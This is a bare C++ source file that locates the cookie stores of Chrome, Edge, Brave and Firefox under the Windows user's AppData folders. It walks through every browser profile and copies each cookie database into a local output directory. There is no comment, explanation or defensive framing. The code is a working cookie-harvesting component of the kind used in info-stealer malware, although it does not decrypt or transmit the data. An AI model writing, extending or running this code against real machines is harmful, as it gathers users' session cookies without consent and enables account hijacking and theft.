#include <filesystem>
#include <string>
#include <vector>

namespace fs = std::filesystem;

std::string getEnv(const char* name) {
    const char* value = std::getenv(name);
    return value ? std::string(value) : std::string();
}

bool pathExists(const fs::path& p) {
    std::error_code ec;
    bool exists = fs::exists(p, ec);
    return !ec && exists;
}

bool isDirectory(const fs::path& p) {
    std::error_code ec;
    bool result = fs::is_directory(p, ec);
    return !ec && result;
}

bool isRegularFile(const fs::path& p) {
    std::error_code ec;
    bool result = fs::is_regular_file(p, ec);
    return !ec && result;
}

bool copyRaw(const fs::path& src, const fs::path& dst) {
    if (src.empty() || dst.empty()) {
        return false;
    }
    std::error_code ec;
    fs::create_directories(dst.parent_path(), ec);
    if (ec) {
        return false;
    }
    if (!isRegularFile(src)) {
        return false;
    }
    fs::copy_file(src, dst, fs::copy_options::overwrite_existing, ec);
    return !ec;
}

fs::path findChromiumCookie(const fs::path& profileDir) {
    fs::path networkCookie = profileDir / "Network" / "Cookies";
    if (pathExists(networkCookie)) return networkCookie;
    fs::path legacyCookie = profileDir / "Cookies";
    if (pathExists(legacyCookie)) return legacyCookie;
    return fs::path();
}

struct ChromiumBrowser {
    std::string name;
    std::string userDataRoot;
};

void copyChromium(const ChromiumBrowser& browser, const fs::path& outputRoot) {
    if (browser.userDataRoot.empty() || !isDirectory(browser.userDataRoot)) {
        return;
    }
    std::error_code ec;
    fs::directory_iterator it(browser.userDataRoot, fs::directory_options::none, ec);
    fs::directory_iterator end;
    while (!ec && it != end) {
        fs::directory_entry entry = *it;
        std::error_code entryEc;
        if (!entry.is_directory(entryEc) || entryEc) {
            it.increment(ec);
            continue;
        }
        fs::path cookie = findChromiumCookie(entry.path());
        if (!cookie.empty()) {
            fs::path profileName = entry.path().filename();
            if (!profileName.empty() && !cookie.filename().empty()) {
                fs::path dst = outputRoot / browser.name / profileName / cookie.filename();
                copyRaw(cookie, dst);
            }
        }
        it.increment(ec);
    }
}

void copyFirefox(const fs::path& profilesRoot, const fs::path& outputRoot) {
    if (profilesRoot.empty() || !isDirectory(profilesRoot)) {
        return;
    }
    std::error_code ec;
    fs::directory_iterator it(profilesRoot, fs::directory_options::none, ec);
    fs::directory_iterator end;
    while (!ec && it != end) {
        fs::directory_entry entry = *it;
        std::error_code entryEc;
        if (!entry.is_directory(entryEc) || entryEc) {
            it.increment(ec);
            continue;
        }
        fs::path cookie = entry.path() / "cookies.sqlite";
        fs::path profileName = entry.path().filename();
        if (!profileName.empty() && !cookie.filename().empty() && pathExists(cookie)) {
            fs::path dst = outputRoot / "Firefox" / profileName / cookie.filename();
            copyRaw(cookie, dst);
        }
        it.increment(ec);
    }
}

int main() {
    try {
        fs::path outputRoot = fs::current_path() / "output";
        std::string localAppData = getEnv("LOCALAPPDATA");
        std::string appData = getEnv("APPDATA");

        std::vector<ChromiumBrowser> browsers = {
            {"Chrome", localAppData + "\\Google\\Chrome\\User Data"},
            {"Edge", localAppData + "\\Microsoft\\Edge\\User Data"},
            {"Brave", localAppData + "\\BraveSoftware\\Brave-Browser\\User Data"},
        };

        for (const auto& browser : browsers) {
            copyChromium(browser, outputRoot);
        }
        copyFirefox(appData + "\\Mozilla\\Firefox\\Profiles", outputRoot);
    } catch (...) {
        return 1;
    }
    return 0;
}
